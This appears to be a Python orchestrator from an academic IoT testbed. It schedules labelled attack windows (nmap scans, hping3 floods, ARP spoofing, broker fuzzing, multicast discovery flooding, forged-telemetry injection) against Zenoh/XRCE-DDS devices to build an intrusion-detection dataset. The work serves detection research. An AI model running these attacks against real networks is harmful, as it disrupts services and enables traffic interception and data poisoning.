#!/usr/bin/env python3
"""
Orquestrador de ataques — testbed D1 (roda no Orange Pi, .102).

Lê configs/campanha-*.yaml, dispara cada ataque na sua janela e grava um log de
RÓTULOS (início/fim/tipo/alvo/porta/rótulo) para a rotulagem por timestamp+IP.

Sessões: a campanha intercala janelas BENIGN (atacante ocioso, só os 6 ESP32 publicando =
tráfego NORMAL) com janelas de ATAQUE. Assim o dataset tem segmentos rotulados dos dois
tipos (modelo CICIDS), e o IoTZoo espelha a MESMA linha do tempo 1:1. Baseline puro =
configs/campanha-benigna.yaml (só janela BENIGN).

Suite de 6 ataques (os MESMOS para as duas campanhas — só muda porta/transporte/multicast):
  1. host_discovery  nmap -sn      recon de hosts vivos
  2. port_scan       nmap -sT/-sU  varredura de portas
  3. dos_flood       hping3        inundação SYN/UDP em DUAS camadas (impacto top do DDS):
                                   DoS-Leve (taxa baixa, detectável/não-destrutivo) e
                                   DoS-Pesado (taxa alta, degrada serviço). Rótulos distintos.
                                   SEMPRE taxa FIXA (taxa_pps), nunca --flood, p/ o IoTZoo espelhar.
  4. mitm_arp        arpspoof      interceptação ARP no L2
  5. fuzzing         socket        entrada malformada no broker (CWE-20, fraqueza #1 do DDS)
  6. discovery_flood socket        abuso do multicast de descoberta (RTPS 7400 / Zenoh scouting 7446)
Fundamentação da escolha (dissertação): DDS-Builder (ERRC/WRSeg 2024) aponta CWE-20
(validação de entrada imprópria) como fraqueza crítica do DDS, impactos DoS/RCE — daí o
peso em fuzzing (#5) e DoS (#3); recon/MitM/discovery completam a taxonomia de IDS.

Uso:
  sudo python3 orchestrator.py campanha-xrce.yaml                  # campanha real (espera as janelas)
  sudo python3 orchestrator.py campanha-xrce.yaml --pilot          # piloto: roda em sequência agora
  sudo python3 orchestrator.py campanha-xrce.yaml --pilot --only port_scan --pilot-min 1
hping3/arpspoof precisam de root; nmap -sT não. Rode com sudo para a campanha completa.
"""
import os, sys, time, csv, subprocess, signal, argparse, datetime, socket, struct, yaml

def ts():
    return datetime.datetime.now().isoformat(timespec="seconds")

def ntp_offset(server, port=123, timeout=3.0):
    """Offset (s) do relógio LOCAL (Orange) vs o servidor NTP (o Pi, que carimba o pcap).
    Pacote NTP cru (sem libs externas). Protege a rotulagem: timestamp do rótulo (Orange)
    e do pcap (Pi) PRECISAM concordar. Positivo = Orange adiantado em relação ao Pi."""
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); s.settimeout(timeout)
    try:
        t1 = time.time()
        s.sendto(b"\x1b" + 47 * b"\0", (server, port))
        data, _ = s.recvfrom(48); t4 = time.time()
    finally:
        s.close()
    u = struct.unpack("!12I", data); NTP_EPOCH = 2208988800
    t2 = u[8] + u[9] / 2.0**32 - NTP_EPOCH   # recebido no Pi
    t3 = u[10] + u[11] / 2.0**32 - NTP_EPOCH  # transmitido pelo Pi
    return ((t2 - t1) + (t3 - t4)) / 2.0

def clock_gate(server, max_off_s):
    """Trava: só deixa a campanha começar se Orange e Pi estiverem colados.
    Faz algumas medidas e usa a mediana (filtra o jitter do Wi-Fi)."""
    # Paciente: espera o NTP ficar pronto (ex.: pós-reboot o timesyncd ainda sincroniza).
    # Tenta por até ~90s antes de desistir; assim um restart logo após boot não aborta à toa.
    offs = []; deadline = time.time() + 90
    while time.time() < deadline and len(offs) < 5:
        try:
            offs.append(ntp_offset(server)); time.sleep(0.3)
        except Exception as e:
            print("   aviso: medida NTP falhou (%s) — aguardando NTP..." % e); time.sleep(3)
    if not offs:
        print("ABORTADO: não consegui medir o relógio contra o Pi (%s) em 90s." % server); sys.exit(2)
    offs.sort(); med = offs[len(offs) // 2]
    print("Relógio Orange↔Pi: offset mediano %.3f s (amostras %s)" %
          (med, ", ".join("%.3f" % o for o in offs)))
    if abs(med) > max_off_s:
        print("ABORTADO: offset %.3f s > limite %.3f s. Sincronize antes de capturar "
              "(timedatectl / aguarde o NTP) — rótulos NÃO alinhariam com o pcap." % (med, max_off_s))
        sys.exit(2)
    print("Relógio OK (dentro de ±%.3f s) — rotulagem confiável." % max_off_s)

def log_label(path, row):
    new = not os.path.exists(path)
    with open(path, "a", newline="") as f:
        w = csv.writer(f)
        if new:
            # 'protocolo' identifica a campanha (XRCE-DDS/Zenoh) — coluna ortogonal ao
            # ataque, p/ análise por protocolo e cruzada no dataset final.
            w.writerow(["inicio", "fim", "protocolo", "tipo", "ferramenta", "alvo", "porta", "rotulo"])
        w.writerow(row)

# ---------------- ataques (comandos IoTEDU) ----------------

def attack_port_scan(a, dur_s):
    """nmap -sT (TCP) + -sU (UDP) em loop até a janela acabar. (IoTEDU port-scanner-tcp/udp)"""
    alvo = a["alvo"]
    end = time.time() + max(dur_s, 1)
    while time.time() < end:
        subprocess.run(["nmap", "-n", "-sT", "-p", "1-10000", alvo],
                       stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        subprocess.run(["nmap", "-n", "-sU", "-p", "7446,7447,8888", alvo],
                       stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        if dur_s <= 0:
            break

def attack_dos_flood(a, dur_s):
    """hping3 SYN (TCP) ou UDP flood, com taxa calibrada p/ não matar o benigno. (IoTEDU *-flood)"""
    alvo = a["alvo"]; porta = str(a.get("porta", 7447))
    transp = a.get("transporte", "tcp"); pps = int(a.get("taxa_pps", 1000))
    iu = max(1, int(1_000_000 / pps))               # microssegundos entre pacotes
    cmd = ["hping3", "-q", "-2" if transp == "udp" else "-S", "-p", porta, "-i", "u%d" % iu, alvo]
    _run_for(cmd, dur_s)

def attack_mitm_arp(a, dur_s):
    """ARP spoof bidirecional entre um nó e o gateway (mesmo L2). (IoTEDU arp-spoof)"""
    n1, n2 = a["alvo_par"]
    subprocess.run(["sysctl", "-w", "net.ipv4.ip_forward=1"],
                   stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    procs = [subprocess.Popen(["arpspoof", "-i", "wlan0", "-t", t, g],
                              stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
             for (t, g) in ((n1, n2), (n2, n1))]
    try:
        time.sleep(dur_s if dur_s > 0 else 60)
    finally:
        for p in procs:
            try:
                p.terminate(); p.wait(timeout=2)
            except Exception:
                p.kill()

def attack_benign(a, dur_s):
    """Janela SEM ataque (sessão NORMAL): o atacante fica OCIOSO e só os 6 ESP32 publicam
    seu tráfego benigno. Serve de baseline rotulado (BENIGN) p/ o IDS e p/ o IoTZoo espelhar.
    Não gera nada — apenas delimita e rotula o período normal."""
    time.sleep(dur_s if dur_s > 0 else 60)

def attack_host_discovery(a, dur_s):
    """nmap -sn (ping/ARP sweep) na sub-rede: reconhecimento de hosts vivos. (recon — ROSPaCe/CICIDS)"""
    rede = a.get("rede", "192.168.0.0/24")
    end = time.time() + max(dur_s, 1)
    while time.time() < end:
        subprocess.run(["nmap", "-n", "-sn", rede],
                       stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        if dur_s <= 0:
            break

def attack_fuzzing(a, dur_s):
    """Fuzzing de entrada malformada no broker (CWE-20, fraqueza #1 do DDS — DDS-Builder/ERRC 2024).
    Abre conexão real (TCP) ou envia datagramas (UDP) ao parser e injeta bytes aleatórios."""
    alvo = a["alvo"]; porta = int(a.get("porta", 7447)); transp = a.get("transporte", "tcp")
    end = time.time() + max(dur_s, 1)
    while time.time() < end:
        try:
            if transp == "udp":
                s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                for _ in range(50):
                    s.sendto(os.urandom(8 + int.from_bytes(os.urandom(1), "big") * 2), (alvo, porta))
                s.close()
            else:
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM); s.settimeout(1.0)
                s.connect((alvo, porta))
                for _ in range(20):
                    s.sendall(os.urandom(8 + int.from_bytes(os.urandom(1), "big") * 2))
                s.close()
        except Exception:
            pass
        time.sleep(0.05)

def attack_discovery_flood(a, dur_s):
    """Inunda o multicast de DESCOBERTA do protocolo com datagramas forjados.
    DDS/RTPS SPDP: 239.255.0.1:7400 | Zenoh scouting: 224.0.0.224:7446. (abuso do discovery)"""
    maddr = a["multicast_addr"]; porta = int(a["multicast_porta"])
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.setsockopt(socket.IPPROTO_IP, socket.IP_MULTICAST_TTL, 2)
    end = time.time() + max(dur_s, 1)
    while time.time() < end:
        try:
            s.sendto(os.urandom(20 + int.from_bytes(os.urandom(1), "big") % 180), (maddr, porta))
        except Exception:
            time.sleep(0.01)
    s.close()

def attack_rogue_publisher(a, dur_s):
    """Rogue publisher — ataque PROTOCOLO-SEMÂNTICO (injeção pub/sub, data poisoning).
    Publica telemetria FORJADA no tópico/keyexpr do testbed como cliente NÃO-autorizado.
    Zenoh: helper zenoh-python -> zenohd. XRCE/DDS: injeção em rt/telemetry (helper próprio)."""
    here = os.path.dirname(os.path.abspath(__file__))
    proto = a.get("protocolo_alvo", "zenoh")
    dur = max(dur_s, 1)
    if proto == "zenoh":
        cmd = ["python3", os.path.join(here, "rogue_zenoh.py"),
               "--router", a.get("router", "tcp/192.168.0.101:7447"),
               "--keyexpr", a.get("keyexpr", "testbed/telemetry"),
               "--duration", str(dur), "--rate", str(a.get("taxa_pps", 10)),
               "--node-id", str(a.get("node_forjado", 99))]
    else:  # xrce/dds — cliente Micro-XRCE puro-Python (rogue_xrce.py)
        cmd = ["python3", os.path.join(here, "rogue_xrce.py"),
               "--agent", a.get("alvo", "192.168.0.101"),
               "--port", str(a.get("porta", 8888)),
               "--duration", str(dur), "--rate", str(a.get("taxa_pps", 10)),
               "--node-id", str(a.get("node_forjado", 255))]
    subprocess.run(cmd)

def _run_for(cmd, dur_s):
    p = subprocess.Popen(cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    try:
        time.sleep(dur_s if dur_s > 0 else 1)
    finally:
        try:
            p.send_signal(signal.SIGINT); time.sleep(0.5); p.terminate(); p.wait(timeout=2)
        except Exception:
            p.kill()

def attack_proto(a, dur_s):
    """Ataques de PROTOCOLO do NetSecBed (binários C: zenoh-pico-* / xrce-dds-*).
    Reproduz os ataques do repo `ataques` sem alterá-los: cada binário recebe
    <ip> <porta> <arg3> por argv (arg3 = threads, ou iterations no proto_fuzzer).
    O binário é re-spawnado até a janela acabar (alguns terminam antes do fim)."""
    here = os.path.dirname(os.path.abspath(__file__))
    binp = os.path.join(here, "bin", a["bin"])
    # argv flexível: se a campanha trouxer "args" (ex.: XRCE quer <ip> <port> = argc 3;
    # discovery_poison quer <ip>), usa-o; senão, forma legada <ip> <porta> <arg3> (Zenoh).
    if a.get("args") is not None:
        argv = [binp] + [str(x) for x in a["args"]]
    else:
        argv = [binp, str(a["alvo"]), str(a.get("porta", 7447)), str(a.get("arg3", 4))]
    end = time.time() + max(dur_s, 1)
    while time.time() < end:
        try:
            p = subprocess.Popen(argv, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        except Exception as e:
            print("   proto_attack não lançou %s: %s" % (a.get("bin"), e)); return
        while time.time() < end and p.poll() is None:
            time.sleep(0.2)
        if p.poll() is None:
            p.send_signal(signal.SIGINT)
            try:
                p.wait(timeout=2)
            except Exception:
                p.kill()

ATTACKS = {
    "benign": attack_benign,
    "host_discovery": attack_host_discovery,
    "port_scan": attack_port_scan,
    "dos_flood": attack_dos_flood,
    "mitm_arp": attack_mitm_arp,
    "fuzzing": attack_fuzzing,
    "discovery_flood": attack_discovery_flood,
    "rogue_publisher": attack_rogue_publisher,
    "proto_attack": attack_proto,
}

# ---------------- orquestração ----------------

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("campaign", help="caminho da configs/campanha-*.yaml")
    ap.add_argument("--pilot", action="store_true", help="roda em sequência AGORA (janelas curtas)")
    ap.add_argument("--pilot-min", type=float, default=1.0, help="minutos por ataque no piloto")
    ap.add_argument("--only", help="rodar só este tipo (ex: port_scan)")
    ap.add_argument("--labels", default="labels.csv", help="arquivo de rótulos de saída")
    ap.add_argument("--max-clock-offset", type=float, default=0.5,
                    help="offset máx Orange↔Pi (s) p/ liberar a campanha (default 0.5)")
    ap.add_argument("--no-clock-check", action="store_true", help="pula o gate de relógio")
    args = ap.parse_args()

    cfg = yaml.safe_load(open(args.campaign))
    proto = {"xrce": "XRCE-DDS", "zenoh": "Zenoh"}.get(cfg.get("protocolo", ""), cfg.get("protocolo", "?"))
    print("== Campanha: %s | protocolo: %s | alvo: %s ==" % (cfg["campanha"], proto, cfg["gateway_ip"]))

    # Gate de relógio: na campanha REAL (não piloto), não começa com relógio torto
    # — senão os rótulos (hora do Orange) não casam com o pcap (hora do Pi).
    if not args.pilot and not args.no_clock_check:
        clock_gate(cfg["gateway_ip"], args.max_clock_offset)

    for a in cfg["ataques"]:
        if args.only and a["tipo"] != args.only:
            continue
        dur_s = int((args.pilot_min if args.pilot else a["duracao_min"]) * 60)
        if not args.pilot:
            t0 = datetime.datetime.strptime(a["inicio"], "%Y-%m-%d %H:%M:%S")
            wait = (t0 - datetime.datetime.now()).total_seconds()
            if wait < -120:
                # janela já venceu há >2min (ex.: reinício no meio) — PULA, não dispara em lote
                print("PULADA %s (%s já passou %.0fs)" % (a["tipo"], a["inicio"], -wait))
                continue
            if wait > 0:
                print("Aguardando %s até %s (%.0fs)" % (a["tipo"], a["inicio"], wait))
                time.sleep(wait)
        alvo = a.get("alvo") or a.get("alvo_par") or a.get("rede") \
            or a.get("multicast_addr") or "rede-benigna"
        ini = ts()
        print(">> INÍCIO %-10s (%s) alvo=%s por %ds" % (a["tipo"], a["ferramenta"], alvo, dur_s))
        try:
            ATTACKS[a["tipo"]](a, dur_s)
        except Exception as e:
            print("   ERRO no ataque %s: %s" % (a["tipo"], e))
        fim = ts()
        print("<< FIM    %-10s" % a["tipo"])
        log_label(args.labels, [ini, fim, proto, a["tipo"], a["ferramenta"], str(alvo), str(a.get("porta", "")), a["rotulo"]])

    print("Rótulos gravados em: %s" % os.path.abspath(args.labels))

if __name__ == "__main__":
    main()
